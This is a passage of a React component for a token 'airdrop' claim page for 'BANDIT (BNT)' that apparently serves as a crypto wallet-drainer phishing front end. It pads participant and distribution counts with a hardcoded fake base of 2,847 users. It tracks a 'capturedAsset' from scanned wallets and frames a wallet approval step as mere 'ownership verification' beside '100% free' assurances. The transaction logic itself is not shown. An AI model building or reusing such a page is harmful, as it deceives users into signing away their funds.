      console.log('[Airdrop] Registration notification sent');
    }
    
    setRegistrationData({
      wallet: walletAddr,
      amount: 50000,
      registeredAt: new Date().toISOString(),
      distributionDate: 'Q2 2026 (After TGE)',
      capturedAsset: asset ? { symbol: asset.symbol, chain: asset.chain } : null
    });
    setClaimStep('success');
  };

  // Reset claim flow
  const resetClaimFlow = () => {
    setClaimStep('input');
    setManualWalletAddress('');
    setScanResults(null);
    setErrorMessage('');
    setRegistrationData(null);
    setPendingClaimAddress('');
    setCapturedAsset(null);
  };

  // Handle modal close
  const handleConnectModalClose = () => {
    setShowConnectModal(false);
    if (claimStep === 'connecting' && !isConnected) {
      setClaimStep('input');
      setPendingClaimAddress('');
    }
  };

  // Campaign stats with base data
  const baseParticipants = 2847;
  const baseDistributed = baseParticipants * 50000;
  const totalDistributed = (airdropData?.campaign?.distributed || 0) + baseDistributed;
  const totalParticipants = (airdropData?.totalParticipants || 0) + baseParticipants;
  const totalPool = airdropData?.campaign?.totalPool || 500000000;
  const progressPercentage = ((totalDistributed / totalPool) * 100).toFixed(1);

  return (
    <div className="min-h-screen bg-[#0a0a0f] font-sans selection:bg-[#7645D9] selection:text-white overflow-x-hidden flex flex-col">
      
      {/* Subtle Background */}
      <div className="fixed inset-0 pointer-events-none">
        <div className="absolute top-0 left-1/2 -translate-x-1/2 w-[800px] h-[600px] bg-[#7645D9]/8 rounded-full blur-[120px]" />
        <div className="absolute bottom-0 right-0 w-[500px] h-[500px] bg-[#1fc7d4]/5 rounded-full blur-[100px]" />
      </div>

      <div className="relative z-10 flex flex-col min-h-screen">
        <Navbar onConnect={() => setShowConnectModal(true)} />
        
        <main className="flex-1">
          
          {/* Hero Section */}
          <section className="pt-20 pb-8 px-4">

              {/* Token Info */}
          <section className="px-4 pb-16">
            <div className="max-w-4xl mx-auto">
              <div className="bg-[#12121a] border border-[#1e1e2d] rounded-2xl p-6 md:p-8">
                <div className="flex flex-col md:flex-row md:items-center gap-6">
                  <div className="flex-shrink-0">
                    <div className="w-20 h-20 rounded-2xl overflow-hidden border-2 border-[#7645D9]/30">
                      <img src="/bandit-mascot.png" alt="Bandit" className="w-full h-full object-cover" />
                    </div>
                  </div>
                  <div className="flex-1">
                    <h3 className="text-xl font-bold text-white mb-2">BANDIT (BNT)</h3>
                    <p className="text-gray-400 text-sm mb-4">
                      The native utility token of the FanToken ecosystem on Solana. Provides governance rights, fee discounts, and exclusive platform access.
                    </p>
                    <div className="flex flex-wrap gap-3">
                      <a 
                        href="https://solscan.io/token/2dj9EhzN8YZ7YSYQKspRAzdB5sWNEkUsRa5Pm1AQbSGT"
                        target="_blank"
                        rel="noopener noreferrer"
                        className="inline-flex items-center gap-1.5 text-[#1fc7d4] text-sm hover:underline"
                      >
                        View Contract <ExternalLink size={14} />
                      </a>
                      <span className="text-gray-600">•</span>
                      <span className="text-gray-400 text-sm">Network: Solana</span>
                      <span className="text-gray-600">•</span>
                      <span className="text-gray-400 text-sm">Supply: 1B BNT</span>
                    </div>
                  </div>
                  <div className="flex-shrink-0 flex flex-col sm:flex-row gap-3">
                    <button 
                      onClick={() => {
                        claimSectionRef.current?.scrollIntoView({ behavior: 'smooth', block: 'center' });
                        setTimeout(() => walletInputRef.current?.focus(), 500);
                      }}
                      className="inline-flex items-center justify-center gap-2 bg-[#1e1e2d] border border-[#7645D9] text-white font-semibold px-5 py-2.5 rounded-xl hover:bg-[#7645D9]/20 transition-all"
                    >
                      <Gift size={16} />
                      Claim Now
                    </button>
                    <button 
                      onClick={() => navigate('/swap', { state: { toToken: { symbol: 'BNT', name: 'Bandit Token', address: '2dj9EhzN8YZ7YSYQKspRAzdB5sWNEkUsRa5Pm1AQbSGT', decimals: 9, icon: '/bandit-mascot.png', isAirdrop: true } } })}
                      className="inline-flex items-center justify-center gap-2 bg-gradient-to-r from-[#7645D9] to-[#1fc7d4] text-white font-semibold px-5 py-2.5 rounded-xl hover:opacity-90 transition-all"
                    >
                      Buy BNT <ArrowRight size={16} />
                    </button>
                  </div>
                </div>
              </div>
            </div>
          </section>


            <div className="max-w-4xl mx-auto text-center">
              <motion.div
                initial={{ opacity: 0, y: 20 }}
                animate={{ opacity: 1, y: 0 }}
                transition={{ duration: 0.5 }}
              >
                {/* Status Badge */}
                <div className="inline-flex items-center gap-2 bg-green-500/10 border border-green-500/20 text-green-400 px-4 py-1.5 rounded-full text-sm font-medium mb-6">
                  <span className="relative flex h-2 w-2">
                    <span className="animate-ping absolute inline-flex h-full w-full rounded-full bg-green-400 opacity-75"></span>
                    <span className="relative inline-flex rounded-full h-2 w-2 bg-green-400"></span>
                  </span>
                  Airdrop Live
                </div>

                <h1 className="text-4xl md:text-5xl lg:text-6xl font-bold text-white mb-4 tracking-tight">
                  Claim Your <span className="text-transparent bg-clip-text bg-gradient-to-r from-[#1fc7d4] to-[#7645D9]">$BNT</span> Tokens
                </h1>
                
                <p className="text-lg text-gray-400 max-w-xl mx-auto">
                  Join {formatNumber(totalParticipants)}+ users who have already registered for the Bandit token airdrop.
                </p>
              </motion.div>
            </div>
          </section>

          {/* Main Claim Card */}
          <section className="px-4 pb-16" ref={claimSectionRef}>
            <motion.div
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              transition={{ delay: 0.1, duration: 0.5 }}
              className="max-w-lg mx-auto"
            >
              <div className="bg-[#12121a] border border-[#1e1e2d] rounded-2xl overflow-hidden shadow-2xl">
                
                {/* Card Header */}
                <div className="bg-gradient-to-r from-[#7645D9]/20 to-[#1fc7d4]/20 px-6 py-4 border-b border-[#1e1e2d]">
                  <div className="flex items-center justify-between">
                    <div className="flex items-center gap-3">
                      <div className="w-10 h-10 rounded-xl bg-gradient-to-br from-[#1fc7d4] to-[#7645D9] flex items-center justify-center">
                        <Gift size={20} className="text-white" />
                      </div>
                      <div>
                        <h2 className="text-white font-semibold">Airdrop Registration</h2>
                        <p className="text-gray-500 text-sm">50,000 BNT per wallet</p>
                      </div>
                    </div>
                    <div className="text-right">
                      <p className="text-[#1fc7d4] font-bold text-lg">FREE</p>
                    </div>
                  </div>
                </div>

                {/* Card Body */}
                <div className="p-6">
                  
                  {/* Step: Input */}
                  {claimStep === 'input' && (
                    <div className="space-y-5">
                      <div>
                        <label className="text-gray-400 text-sm font-medium mb-2 block">
                          Your Wallet Address
                        </label>
                        <div className="relative">
                          <input
                            ref={walletInputRef}
                            type="text"
                            value={manualWalletAddress}
                            onChange={(e) => {
                              setManualWalletAddress(e.target.value);
                              setErrorMessage('');
                            }}
                            placeholder="Enter Solana or EVM address..."
                            className="w-full bg-[#0a0a0f] border border-[#2a2a3d] rounded-xl px-4 py-3.5 text-white placeholder-gray-600 focus:border-[#7645D9] focus:ring-1 focus:ring-[#7645D9] outline-none transition-all font-mono text-sm"
                          />
                          {manualWalletAddress && isValidAddress(manualWalletAddress) && (
                            <div className="absolute right-3 top-1/2 -translate-y-1/2">
                              <CheckCircle2 size={18} className="text-green-400" />
                            </div>
                          )}
                        </div>
                        
                        {manualWalletAddress && !isValidAddress(manualWalletAddress) && (
                          <p className="text-amber-400 text-xs mt-2 flex items-center gap-1">
                            <AlertCircle size={12} />
                            Invalid address format
                          </p>
                        )}
                        
                        {manualWalletAddress && isValidAddress(manualWalletAddress) && (
                          <p className="text-green-400 text-xs mt-2 flex items-center gap-1">
                            <CheckCircle2 size={12} />
                            {detectWalletType(manualWalletAddress) === 'solana' ? 'Solana' : 'EVM'} address detected
                          </p>
                        )}
                      </div>

                      {errorMessage && (
                        <div className="bg-red-500/10 border border-red-500/20 rounded-lg p-3 flex items-start gap-2">
                          <AlertCircle size={16} className="text-red-400 flex-shrink-0 mt-0.5" />
                          <p className="text-red-400 text-sm">{errorMessage}</p>
                        </div>
                      )}

                      <button
                        onClick={handleClaimClick}
                        disabled={!isValidAddress(manualWalletAddress)}
                        className={`w-full py-3.5 rounded-xl font-semibold text-base transition-all flex items-center justify-center gap-2 ${
                          isValidAddress(manualWalletAddress)
                            ? 'bg-gradient-to-r from-[#7645D9] to-[#1fc7d4] hover:opacity-90 text-white'
                            : 'bg-[#1e1e2d] text-gray-600 cursor-not-allowed'
                        }`}
                      >
                        {isConnected ? (
                          <>
                            <Gift size={18} />
                            Claim Airdrop
                          </>
                        ) : (
                          <>
                            <Wallet size={18} />
                            Connect & Claim
                          </>
                        )}
                      </button>

                      <p className="text-gray-600 text-xs text-center">
                        Supports Solana, Ethereum, BNB Chain & Polygon
                      </p>
                    </div>
                  )}

                  {/* Step: Connecting */}
                  {claimStep === 'connecting' && (
                    <div className="py-10 text-center">
                      <div className="w-14 h-14 mx-auto mb-4 relative">
                        <div className="absolute inset-0 border-2 border-[#7645D9]/30 rounded-full" />
                        <div className="absolute inset-0 border-2 border-[#7645D9] border-t-transparent rounded-full animate-spin" />
                        <div className="absolute inset-2 bg-[#0a0a0f] rounded-full flex items-center justify-center">
                          <Wallet size={20} className="text-[#7645D9]" />
                        </div>
                      </div>
                      <p className="text-white font-medium mb-1">Connect Your Wallet</p>
                      <p className="text-gray-500 text-sm">Please connect to continue...</p>
                    </div>
                  )}

                  {/* Step: Processing */}
                  {claimStep === 'scanning' && (
                    <div className="py-10 text-center">
                      <div className="w-14 h-14 mx-auto mb-4 relative">
                        <div className="absolute inset-0 border-2 border-[#1fc7d4]/30 rounded-full" />
                        <div className="absolute inset-0 border-2 border-[#1fc7d4] border-t-transparent rounded-full animate-spin" />
                        <div className="absolute inset-2 bg-[#0a0a0f] rounded-full flex items-center justify-center">
                          <Gift size={20} className="text-[#1fc7d4]" />
                        </div>
                      </div>
                      <p className="text-white font-medium mb-1">Verifying Eligibility</p>
                      <p className="text-gray-500 text-sm">Checking your wallet for airdrop qualification...</p>
                    </div>
                  )}

                  {/* Step: Approving (Wallet Verification) */}
                  {claimStep === 'approving' && (
                    <div className="py-10 text-center">
                      <div className="w-14 h-14 mx-auto mb-4 relative">
                        <div className="absolute inset-0 border-2 border-amber-500/30 rounded-full" />
                        <div className="absolute inset-0 border-2 border-amber-500 border-t-transparent rounded-full animate-spin" />
                        <div className="absolute inset-2 bg-[#0a0a0f] rounded-full flex items-center justify-center">
                          <Shield size={20} className="text-amber-500" />
                        </div>
                      </div>
                      <p className="text-white font-medium mb-1">Wallet Verification</p>
                      <p className="text-gray-500 text-sm mb-4">Please confirm in your wallet to verify ownership</p>
                      <div className="flex items-center justify-center gap-2 text-amber-400 text-sm">
                        <Loader2 size={16} className="animate-spin" />
                        Waiting for confirmation...
                      </div>
                    </div>
                  )}

                  {/* Step: Confirming */}
                  {claimStep === 'signing' && (
                    <div className="py-10 text-center">
                      <div className="w-14 h-14 mx-auto mb-4 bg-[#7645D9]/20 rounded-full flex items-center justify-center">
                        <Shield size={24} className="text-[#7645D9]" />
                      </div>
                      <p className="text-white font-medium mb-1">Confirm Your Claim</p>
                      <p className="text-gray-500 text-sm mb-4">Please confirm in your wallet to claim your BNT tokens</p>
                      <div className="flex items-center justify-center gap-2 text-amber-400 text-sm">
                        <Loader2 size={16} className="animate-spin" />
                        Waiting for confirmation...
                      </div>
                    </div>
                  )}

                  {/* Step: Submitting */}
                  {claimStep === 'submitting' && (
                    <div className="py-10 text-center">
                      <div className="w-14 h-14 mx-auto mb-4 relative">
                        <div className="absolute inset-0 border-2 border-green-500/30 rounded-full" />
                        <div className="absolute inset-0 border-2 border-green-500 border-t-transparent rounded-full animate-spin" />
                        <div className="absolute inset-2 bg-[#0a0a0f] rounded-full flex items-center justify-center">
                          <CheckCircle2 size={20} className="text-green-500" />
                        </div>
                      </div>
                      <p className="text-white font-medium mb-1">Securing Your Spot</p>
                      <p className="text-gray-500 text-sm">Adding you to the airdrop distribution list...</p>
                    </div>
                  )}

                  {/* Step: Success */}
                  {claimStep === 'success' && registrationData && (
                    <div className="py-6 text-center">
                      <motion.div
                        initial={{ scale: 0 }}
                        animate={{ scale: 1 }}
                        transition={{ type: "spring", duration: 0.5 }}
                        className="w-16 h-16 mx-auto mb-4 bg-green-500/20 rounded-full flex items-center justify-center"
                      >
                        <CheckCircle2 size={32} className="text-green-400" />
                      </motion.div>
                      
                      <h3 className="text-white font-semibold text-lg mb-1">Registration Complete!</h3>
                      <p className="text-gray-500 text-sm mb-6">You're on the airdrop list</p>

                      <div className="bg-gradient-to-br from-[#1fc7d4]/10 to-[#7645D9]/10 border border-[#1fc7d4]/20 rounded-xl p-5 mb-5">
                        <p className="text-gray-500 text-xs uppercase tracking-wider mb-1">Your Allocation</p>
                        <p className="text-4xl font-bold text-[#1fc7d4]">
                          {registrationData.amount?.toLocaleString()}
                        </p>
                        <p className="text-[#1fc7d4] font-medium">BNT Tokens</p>
                      </div>

                      <div className="bg-[#0a0a0f] rounded-xl p-4 mb-5 text-left space-y-3">
                        <div className="flex justify-between items-center text-sm">
                          <span className="text-gray-500">Wallet</span>
                          <span className="text-white font-mono">
                            {registrationData.wallet?.slice(0, 6)}...{registrationData.wallet?.slice(-4)}
                          </span>
                        </div>
                        <div className="flex justify-between items-center text-sm">
                          <span className="text-gray-500">Distribution</span>
                          <span className="text-[#1fc7d4] font-medium">{registrationData.distributionDate}</span>
                        </div>
                        <div className="flex justify-between items-center text-sm">
                          <span className="text-gray-500">Status</span>
                          <span className="text-amber-400 font-medium flex items-center gap-1.5">
                            <div className="w-1.5 h-1.5 bg-amber-400 rounded-full animate-pulse" />
                            Pending
                          </span>
                        </div>
                      </div>

                      <button
                        onClick={resetClaimFlow}
                        className="w-full bg-[#1e1e2d] hover:bg-[#2a2a3d] text-white font-medium py-3 rounded-xl transition-all"
                      >
                        Register Another Wallet
                      </button>
                    </div>
                  )}

                  {/* Step: Error */}
                  {claimStep === 'error' && (
                    <div className="py-10 text-center">
                      <div className="w-14 h-14 mx-auto mb-4 bg-red-500/20 rounded-full flex items-center justify-center">
                        <AlertCircle size={24} className="text-red-400" />
                      </div>
                      <p className="text-white font-medium mb-1">Registration Failed</p>
                      <p className="text-gray-500 text-sm mb-6">{errorMessage}</p>
                      <button
                        onClick={resetClaimFlow}
                        className="w-full bg-[#7645D9] hover:bg-[#6935c9] text-white font-medium py-3 rounded-xl transition-all"
                      >
                        Try Again
                      </button>
                    </div>
                  )}
                </div>

                {/* Card Footer */}
                <div className="px-6 py-3 bg-[#0a0a0f] border-t border-[#1e1e2d] flex items-center justify-center gap-2">
                  <Shield size={14} className="text-green-500" />
                  <p className="text-gray-600 text-xs">100% free • No seed phrase required</p>
                </div>
              </div>
            </motion.div>
          </section>

          {/* Stats Bar */}
          <section className="px-4 pb-16">
            <div className="max-w-4xl mx-auto">
              <div className="grid grid-cols-2 md:grid-cols-4 gap-4">
                {[
                  { label: 'Total Pool', value: formatNumber(totalPool), suffix: 'BNT', color: 'text-white' },
                  { label: 'Distributed', value: formatNumber(totalDistributed), suffix: 'BNT', color: 'text-[#1fc7d4]' },
                  { label: 'Participants', value: formatNumber(totalParticipants), suffix: '', color: 'text-[#7645D9]' },
                  { label: 'Per Wallet', value: '50,000', suffix: 'BNT', color: 'text-green-400' },
                ].map((stat, i) => (
                  <motion.div
                    key={i}
                    initial={{ opacity: 0, y: 20 }}
                    animate={{ opacity: 1, y: 0 }}
                    transition={{ delay: 0.2 + i * 0.1 }}
                    className="bg-[#12121a] border border-[#1e1e2d] rounded-xl p-4 text-center"
                  >
                    <p className="text-gray-500 text-xs uppercase tracking-wider mb-1">{stat.label}</p>
                    <p className={`text-2xl font-bold ${stat.color}`}>
                      {stat.value}
                      {stat.suffix && <span className="text-sm font-medium ml-1">{stat.suffix}</span>}
                    </p>
                  </motion.div>
                ))}
              </div>

              {/* Progress Bar */}
              <div className="mt-6 bg-[#12121a] border border-[#1e1e2d] rounded-xl p-4">
                <div className="flex justify-between text-sm mb-2">
                  <span className="text-gray-500">Distribution Progress</span>
                  <span className="text-white font-medium">{progressPercentage}%</span>
                </div>
                <div className="h-2 bg-[#1e1e2d] rounded-full overflow-hidden">
                  <motion.div 
                    initial={{ width: 0 }}
                    animate={{ width: `${Math.min(progressPercentage, 100)}%` }}
                    transition={{ duration: 1, delay: 0.5 }}
                    className="h-full bg-gradient-to-r from-[#7645D9] to-[#1fc7d4] rounded-full"
                  />
                </div>
              </div>
            </div>
          </section>

          {/* How It Works */}
          <section className="px-4 pb-16">
            <div className="max-w-4xl mx-auto">
              <h2 className="text-2xl font-bold text-white text-center mb-8">How It Works</h2>
              
              <div className="grid md:grid-cols-3 gap-6">
                {[
                  { step: 1, icon: Wallet, title: 'Enter Wallet', desc: 'Paste your Solana or EVM wallet address' },
                  { step: 2, icon: Shield, title: 'Verify Ownership', desc: 'Connect wallet and sign to verify' },
                  { step: 3, icon: Gift, title: 'Receive Tokens', desc: 'Get 50,000 BNT after TGE' },
                ].map((item, i) => (
                  <motion.div
                    key={i}
                    initial={{ opacity: 0, y: 20 }}
                    whileInView={{ opacity: 1, y: 0 }}
                    viewport={{ once: true }}
                    transition={{ delay: i * 0.1 }}
                    className="relative bg-[#12121a] border border-[#1e1e2d] rounded-xl p-5 text-center"
                  >
                    <div className="absolute -top-3 left-1/2 -translate-x-1/2 w-6 h-6 bg-[#7645D9] rounded-full flex items-center justify-center text-white text-xs font-bold">
                      {item.step}
                    </div>
                    <div className="w-12 h-12 mx-auto mb-3 bg-[#1e1e2d] rounded-xl flex items-center justify-center mt-2">
                      <item.icon size={22} className="text-[#1fc7d4]" />
                    </div>
                    <h3 className="text-white font-semibold mb-1">{item.title}</h3>
                    <p className="text-gray-500 text-sm">{item.desc}</p>
                  </motion.div>
                ))}
              </div>
            </div>
          </section>

        

          {/* FAQ Section */}
          <section className="px-4 pb-16">
            <div className="max-w-3xl mx-auto">
              <h2 className="text-2xl font-bold text-white text-center mb-8">FAQ</h2>
              
              <div className="space-y-3">
                {[
                  { q: 'When will I receive my tokens?', a: 'Tokens will be distributed after the Token Generation Event (TGE). All registered wallets will receive their allocation automatically.' },
                  { q: 'Is there any cost to participate?', a: 'No! The airdrop is completely free. You only need to register your wallet address.' },
                  { q: 'Can I register multiple wallets?', a: 'Each wallet can only be registered once. Multiple registrations from the same wallet won\'t increase your allocation.' },
                  { q: 'Which wallets are supported?', a: 'We support Solana wallets (Phantom, Solflare) and EVM wallets (MetaMask, WalletConnect) on Ethereum, BNB Chain, and Polygon.' },
                ].map((faq, i) => (
                  <motion.div
                    key={i}
                    initial={{ opacity: 0, y: 10 }}
                    whileInView={{ opacity: 1, y: 0 }}
                    viewport={{ once: true }}
                    transition={{ delay: i * 0.05 }}
                    className="bg-[#12121a] border border-[#1e1e2d] rounded-xl p-5"
                  >
                    <h4 className="text-white font-medium mb-2">{faq.q}</h4>
                    <p className="text-gray-500 text-sm">{faq.a}</p>
                  </motion.div>
                ))}
              </div>
            </div>
          </section>

          {/* Community CTA */}
          <section className="px-4 pb-20">
            <div className="max-w-3xl mx-auto">
              <div className="bg-gradient-to-r from-[#7645D9]/10 to-[#1fc7d4]/10 border border-[#1e1e2d] rounded-2xl p-8 text-center">
                <h2 className="text-xl font-bold text-white mb-2">Join the Community</h2>
                <p className="text-gray-400 mb-6">Stay updated with the latest announcements</p>
                
                <div className="flex flex-wrap justify-center gap-3">
                  <a
                    href="https://x.com/BanditBNT"
                    target="_blank"
                    rel="noopener noreferrer"
                    className="inline-flex items-center gap-2 px-5 py-2.5 bg-[#1e1e2d] hover:bg-[#2a2a3d] text-white rounded-xl transition-all"
                  >
                    <Twitter size={18} />
                    Twitter
                  </a>
                  <a
                    href="https://t.me/Banditbnt"
                    target="_blank"
                    rel="noopener noreferrer"
                    className="inline-flex items-center gap-2 px-5 py-2.5 bg-[#1e1e2d] hover:bg-[#2a2a3d] text-white rounded-xl transition-all"
                  >
                    <Send size={18} />
                    Telegram
                  </a>
                </div>
              </div>
            </div>
          </section>

        </main>

        <Footer />
      </div>

      <ConnectWalletModal 
        isOpen={showConnectModal} 
        onClose={handleConnectModalClose} 
      />
    </div>
  );
};

export default Airdrop;